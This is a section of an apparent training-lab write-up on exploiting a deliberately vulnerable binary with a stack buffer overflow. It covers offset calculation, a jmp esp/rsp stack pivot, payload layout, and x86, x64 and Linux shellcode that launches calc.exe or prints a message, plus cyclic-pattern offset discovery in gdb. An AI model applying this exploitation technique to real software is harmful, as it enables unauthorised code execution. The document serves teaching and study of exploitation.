# 2. Offset and payload layout

The 64-byte buffer is followed by one saved frame-pointer slot and then the saved return address:

```text
offset = LAB_BUF_SIZE + pointer_size
       = 64 + 4 = 68   (x86)
       = 64 + 8 = 72   (x64 and ELF64)
```

## Stack pivot

The saved return address is overwritten with the address of a one-instruction gadget embedded in the target:

```asm
; PE32
jmp esp     ; ff e4

; PE32+ / ELF64
jmp rsp     ; ff e4
```

The gadget appears as the global symbol `stack_pivot`. The exploit parses each binary, verifies that the symbol contains `ff e4`, and uses its resolved virtual address. Nothing is hardcoded per build.

## Payload

```text
[ 64 x 'A' ][ forged saved BP ][ &stack_pivot ][ shellcode ]
```

`jmp rsp/esp` lands on the byte immediately after the saved return address, which is the first shellcode byte.

### x86 shellcode

```text
call next
pop eax
add eax, 0x17          ; address of "calc.exe"
push 5                 ; SW_SHOW
push eax
call dword ptr [WinExec IAT]
push 0x42
call dword ptr [ExitProcess IAT]
db "calc.exe", 0
```

`WinExec` and `ExitProcess` are `WINAPI`/stdcall, so the callees clean their arguments.

### x64 shellcode

```text
call next / pop rax / add rax, disp32
mov rcx, rax           ; "calc.exe"
mov edx, 5
and rsp, -16
sub rsp, 0x20          ; shadow space
mov rax, WinExec IAT
call qword ptr [rax]
mov ecx, 0x42
mov rax, ExitProcess IAT
call qword ptr [rax]
db "calc.exe", 0
```

`and rsp, -16` makes the call alignment deterministic; `sub rsp, 0x20` reserves the Microsoft x64 shadow space.

### Linux shellcode

```text
and rsp, -16
mov eax, 1             ; SYS_write
mov edi, 1
lea rsi, [rip + disp32]
mov edx, message_len
syscall
mov edi, 42
mov eax, 60            ; SYS_exit
syscall
```

The message follows the instructions and is located with a RIP-relative `lea`.

## Finding the offset independently

```sh
./build/cyclic gen 128 > pattern.bin
gdb --args ./build/vuln_native
# run with the pattern, read the overwritten bytes, convert to hex
./build/cyclic find 71616161 pattern.bin
```

`qaaa` at byte 64 means the saved frame pointer starts at 64; adding 8 gives the return-address offset 72. On x86 the same arithmetic uses 4.
